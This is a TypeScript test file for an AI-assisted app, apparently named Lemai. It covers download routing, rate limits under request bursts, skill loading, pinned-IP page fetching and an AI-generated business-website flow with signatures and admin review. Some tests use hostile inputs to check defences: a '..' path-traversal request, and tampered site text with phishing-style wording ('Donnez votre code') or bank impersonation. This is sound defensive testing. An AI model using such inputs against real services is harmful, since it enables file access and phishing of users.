  assert.deepEqual((await call({ mode: 'locate', task_id: live.task_id, target: 'x', goal: '', image: JPEG }, 'alice')).json, { point: null });
  assert.equal((await call(code(), 'alice')).json.message.text, 'Done');
  outside.claude = () => { throw new Error('down'); };
  for (const b of [ask(), guide(), code()]) assert.equal((await call(b, 'alice')).status, 502);
});

test('downloads: the newest file by its fixed name, nothing outside releases/', async () => {
  const files: Record<string, string> = { 'releases/latest.json': JSON.stringify({ tag_name: 'v1.0.0', latest: { 'Lemai-Mac.dmg': 'Lemai-1.0.0.dmg' } }), 'releases/v1.0.0/Lemai-1.0.0.dmg': 'dmg' };
  const get = async (k: string) => (k in files ? { body: files[k], size: files[k].length, httpEtag: '"e"', json: async () => JSON.parse(files[k]), writeHttpMetadata() {} } : null);
  const ask = (path: string[], method = 'GET') => onRequest({ request: { method }, params: { path }, env: { DOWNLOADS: { get, head: get } } } as Any);
  assert.equal(await (await ask(['latest', 'Lemai-Mac.dmg'])).text(), 'dmg');
  assert.match((await ask(['v1.0.0', 'Lemai-1.0.0.dmg'])).headers.get('cache-control')!, /immutable/);
  assert.match((await ask(['latest.json'])).headers.get('cache-control')!, /max-age=300/);
  assert.equal(await (await ask(['v1.0.0', 'Lemai-1.0.0.dmg'], 'HEAD')).text(), '');
  for (const [p, m, s] of [[['latest', 'nope'], 'GET', 404], [['..', 'x'], 'GET', 404], [[], 'GET', 404], [['v9', 'x'], 'GET', 404], [['latest.json'], 'POST', 405]] as const) assert.equal((await ask([...p], m)).status, s);
});

test('a crowd: everything at once never passes a limit, and nobody waits for another user', async () => {
  const { pg, call } = await start('guide');
  outside.net = async () => { await new Promise((r) => setTimeout(r, 5)); return gemini({ text: 'ok' }); };
  // Each question first reserves the most it could cost, so a Free user has a few in flight at a time, never 40.
  const burst = (user: string, n: number) => Promise.all(Array.from({ length: n }, () => call(ask(), user))).then((rs) => rs.filter((r) => r.status === 200).length);
  const [alice, bob] = await Promise.all([burst('alice', 40), burst('bob', 2)]);
  assert.ok(alice >= 1 && alice <= 5, String(alice));
  assert.equal(bob, 2);
  let total = alice;
  for (let i = 0; i < 12; i++) total += await burst('alice', 3);
  assert.equal(total, 20); // Free's day, exactly
  const spent = (await pg.query<Any>('select sum(cost)::int c from public.ai_usage where user_id = $1', [ALICE])).rows[0].c;
  assert.ok(spent < 100_000, String(spent));
});

test('guide, Coding: Lemai\'s own skills are chosen and used; without the library it works all the same', async () => {
  const { pg, call } = await start('guide', { NVIDIA_API_KEY: 'n' });
  await pg.query("insert into public.profiles (id, plan) values ($1, 'pro')", [ALICE]);
  let up = false, system = '';
  outside.net = (u, init) => {
    if (u.endsWith('/skills/index.json')) return up ? { json: [{ pack: 'p', name: 'page-cro', description: 'Improve a landing page' }] } : { status: 500 };
    if (u.endsWith('SKILL.md')) return { text: '---\nname: page-cro\n---\nPut the offer first.' };
    const b = JSON.parse(init.body);
    if (!b.tools) return openai({ content: 'page-cro' });
    system = b.messages[0].content;
    return openai({ content: 'Done' });
  };
  const m = [{ role: 'user', text: 'Improve my landing page' }];
  assert.equal((await call(code(m), 'alice')).json.message.text, 'Done');
  assert.ok(!system.includes('Put the offer first.'));
  up = true;
  assert.equal((await call(code(m), 'alice')).json.message.text, 'Done');
  assert.ok(system.includes('Put the offer first.'));
});

test('a page is fetched from the address that was checked, under its own name', async () => {
  const g = globalThis as Any, was = g.Deno, asked: string[] = [];
  const conn = (answer: string) => ({
    readable: new Response(answer).body, writable: new WritableStream({ write(c) { asked.push(new TextDecoder().decode(c)); } }),
    close() { asked.push('closed'); }, handshake: async () => { asked.push('handshake'); },
  });
  g.Deno = {
    connect: async ({ hostname, port }: Any) => { asked.push(`${hostname}:${port}`); if (hostname === '192.0.2.1') throw new Error('refused'); return conn('HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nContent-Length: 2\r\n\r\nhi'); },
    startTls: async (c: Any, { hostname }: Any) => { asked.push(`tls ${hostname}`); return c; },
  };
  try {
    const page = await pinnedFetch(new URL('https://site.example/a?b=1'), ['192.0.2.1', '192.0.2.2'], {}, AbortSignal.timeout(2000));
    assert.equal(new TextDecoder().decode(page.body), 'hi');
    assert.deepEqual(asked.slice(0, 4), ['192.0.2.1:443', '192.0.2.2:443', 'tls site.example', 'handshake']);
    assert.match(asked[4], /^GET \/a\?b=1 HTTP\/1\.1\r\nHost: site\.example/);
    await assert.rejects(pinnedFetch(new URL('http://site.example/'), ['192.0.2.1'], {}, AbortSignal.timeout(2000)), /refused/);
    g.Deno.connect = () => new Promise(() => {});
    const keep = setInterval(() => {}, 20);
    await assert.rejects(pinnedFetch(new URL('http://site.example/'), ['192.0.2.2'], {}, AbortSignal.timeout(50)), /too long/).finally(() => clearInterval(keep));
  } finally { g.Deno = was; }
});

const CAFE = { name: 'Café Nour', lang: 'fr', look: 'cafe', art: 'coffee', tag: 'Petit-déjeuner à Agdal', about: null, city: 'Rabat', hours: null, items: [{ n: 'Msemen', p: 8, d: null }, { n: 'Café noir', p: 12, d: null }] };
test('sites: a message becomes a site, and only what the AI checked goes online', async () => {
  const { pg, call } = await start('sites', { GEMINI_API_KEY: 'k', SITE_REVIEW_FIRST: '0' });
  const make = (answer: Any, body: Any = {}, who = '') => { outside.net = () => gemini({ text: JSON.stringify(answer) }); return call({ action: 'make', text: '3ndi café f Agdal', ...body }, who); };
  assert.equal((await call({ action: 'make', text: ' ' })).status, 400);
  assert.deepEqual((await make({ refuse: 'Non' })).json, { refuse: 'Non' });
  assert.equal((await make({ items: [] })).status, 503); // no name: not a site
  const { site, sig } = (await make(CAFE)).json; // no account
  assert.deepEqual(site, CAFE);
  const extra = { color: 1, phone: '06 12 34 56 78', insta: '@cafe.nour' };
  const put = (body: Any, who = 'alice') => call({ action: 'publish', ...body }, who);
  assert.equal((await put({ site, sig, extra }, '')).status, 401);
  assert.equal((await put({ site, sig, extra }, 'bob')).json.error, 'confirm'); // unconfirmed email
  assert.equal((await put({ site: { ...site, tag: 'Donnez votre code' }, sig, extra })).json.error, 'again'); // not what the AI wrote
  assert.equal((await put({ extra })).json.error, 'again'); // nothing to keep yet
  assert.equal((await put({ site, sig, extra: { ...extra, phone: '123' } })).json.error, 'phone');
  assert.deepEqual((await put({ site, sig, extra })).json, { slug: 'cafe-nour', state: 'live' });
  const page = async () => (await pg.query<Any>("select public.site_page('cafe-nour') as v")).rows[0].v;
  assert.deepEqual(await page(), { site: CAFE, extra: { look: '', color: 1, phone: '212612345678', insta: 'cafe.nour', cover: '', photos: {} }, line: true });

  // A photo is looked at first, follows its item when the list changes, and goes when the site goes.
  const photo = (ok: boolean, body: Any) => { outside.net = () => gemini({ text: JSON.stringify({ ok }) }); return call({ action: 'photo', image: JPEG, ...body }, 'alice'); };
  assert.equal((await photo(true, { slot: 5 })).json.error, 'bad_slot');
  assert.equal((await photo(true, { slot: 0, image: 'aGVsbG8=' })).json.error, 'bad_image');
  assert.equal((await photo(false, { slot: 0 })).json.error, 'photo_refused');
  const p0 = (await photo(true, { slot: 0 })).json.extra.photos[0];
  assert.match(p0, /^cafe-nour\/[0-9a-f]{16}\.jpg$/);
  await photo(true, { slot: 0 });
  assert.equal(files.size, 1); // the replaced one is gone
  const next = (await make({ ...CAFE, items: [CAFE.items[1], CAFE.items[0]] }, { now: site, sig })).json;
  const evil = { ...site, tag: 'Donnez votre code' };
  assert.equal((await make(CAFE, { now: evil, sig })).json.error, 'again'); // text the AI never saw can't be handed in to be signed
  let told = ''; outside.net = (_u, i) => { told = i.body; return gemini({ text: JSON.stringify(CAFE) }); };
  await call({ action: 'make', text: 'zid jus', now: evil }, 'alice');
  assert.ok(told.includes('Agdal') && !told.includes('Donnez votre code')); // their own site is changed instead
  await put({ site: next.site, sig: next.sig, extra });
  assert.deepEqual(Object.keys((await page()).extra.photos), ['1']);
  outside.net = async () => { await pg.query("update public.sites set state = 'waiting'"); return gemini({ text: '{"ok":true}' }); };
  assert.equal((await call({ action: 'photo', slot: 0, image: JPEG }, 'alice')).status, 409); // its state changed while the AI looked
  assert.equal(files.size, 1);
  await pg.query("update public.sites set state = 'live'");
  await put({ extra: { ...extra, color: 3 } }); // colours alone need no new text
  assert.equal(files.size, 1);
  assert.equal((await page()).extra.color, 3);

  // Words of a bank wait for a person; a hidden site can't show itself again by an edit.
  const bank = (await make({ ...CAFE, tag: 'Votre banque Attijari' })).json;
  assert.equal((await put({ site: bank.site, sig: bank.sig, extra })).json.state, 'waiting');
  assert.equal(await page(), null);
  const fewer = (await make({ ...CAFE, items: [CAFE.items[1]] })).json;
  await put({ site: fewer.site, sig: fewer.sig, extra });
  assert.equal(files.size, 0); // the photo of an item that is gone goes too
  await pg.query("select public.site_review('cafe-nour', 'hidden')");
  assert.equal((await photo(true, { slot: 0 })).json.error, 'hidden');
  assert.equal((await put({ site, sig, extra })).json.state, 'hidden');
  assert.deepEqual((await call({ action: 'delete' }, 'alice')).json, { ok: true });
  assert.equal(files.size, 0);
  assert.equal((await put({ site, sig, extra })).json.state, 'hidden'); // nor by deleting it and making a new one
  await pg.query("select public.site_review('cafe-nour', 'live', (select updated_at from public.sites where slug = 'cafe-nour'))"); // the owner changes their mind
  await call({ action: 'delete' }, 'alice');
  assert.equal((await put({ site, sig, extra })).json.state, 'live');
  await call({ action: 'delete' }, 'alice');
  assert.equal((await call({ action: 'delete' }, 'alice')).status, 404);

  await pg.query("update public.site_makes set n = 60 where who <> $1", [ALICE]);
  assert.equal((await make(CAFE)).status, 429); // the day is used up
  assert.equal((await make(CAFE, {}, 'alice')).status, 200); // an account has its own count
  outside.net = () => ({ status: 503 });
  assert.equal((await call({ action: 'make', text: 'café' }, 'alice')).status, 503);
});

test('sites: the first ones wait for the owner, who shows or hides them in the dashboard', async () => {
  const pg = await db(), sites = await serve('sites', { GEMINI_API_KEY: 'k' }, admin(pg, USERS));
  outside.net = () => gemini({ text: JSON.stringify(CAFE) });
  const { site, sig } = (await sites({ action: 'make', text: 'café' })).json;
  assert.equal((await sites({ action: 'publish', site, sig, extra: { phone: '+212 612-345678' } }, 'alice')).json.state, 'waiting');
  const call = await serve('admin', {}, admin(pg, USERS));
  await pg.query('insert into public.admins (user_id) values ($1)', [ALICE]);
  assert.equal((await call({ action: 'sites' }, 'alice')).json.error, 'second_step');
  const list = (await call({ action: 'sites' }, 'face')).json;
  assert.deepEqual([list.total, list.sites[0].slug, list.sites[0].state], [1, 'cafe-nour', 'waiting']);
  assert.deepEqual([list.sites[0].site, list.sites[0].extra.phone], [CAFE, '212612345678']); // all of it is there to look at
  const decide = (state: string, seen?: string) => call({ action: 'site', slug: 'cafe-nour', state, seen }, 'face').then((r: Any) => r.json);
  await sites({ action: 'publish', extra: { phone: '+212 612-345679' } }, 'alice');
  assert.deepEqual(await decide('live', list.sites[0].updated_at), { ok: false }); // changed since the owner looked
  assert.deepEqual(await decide('live'), { ok: false });
  assert.deepEqual(await decide('live', (await call({ action: 'sites' }, 'face')).json.sites[0].updated_at), { ok: true });
  assert.ok((await pg.query<Any>("select public.site_page('cafe-nour') as v")).rows[0].v);
  assert.equal((await call({ action: 'site', slug: 'cafe-nour', state: 'gone' }, 'face')).status, 400);
  files.add('cafe-nour/0123456789abcdef.jpg'); files.add('cafe-nour-2/0123456789abcdef.jpg');
  assert.deepEqual(await decide('hidden'), { ok: true });
  assert.deepEqual([...files], ['cafe-nour-2/0123456789abcdef.jpg']); // hiding takes this site's photos away, and only those
  files.clear();
});
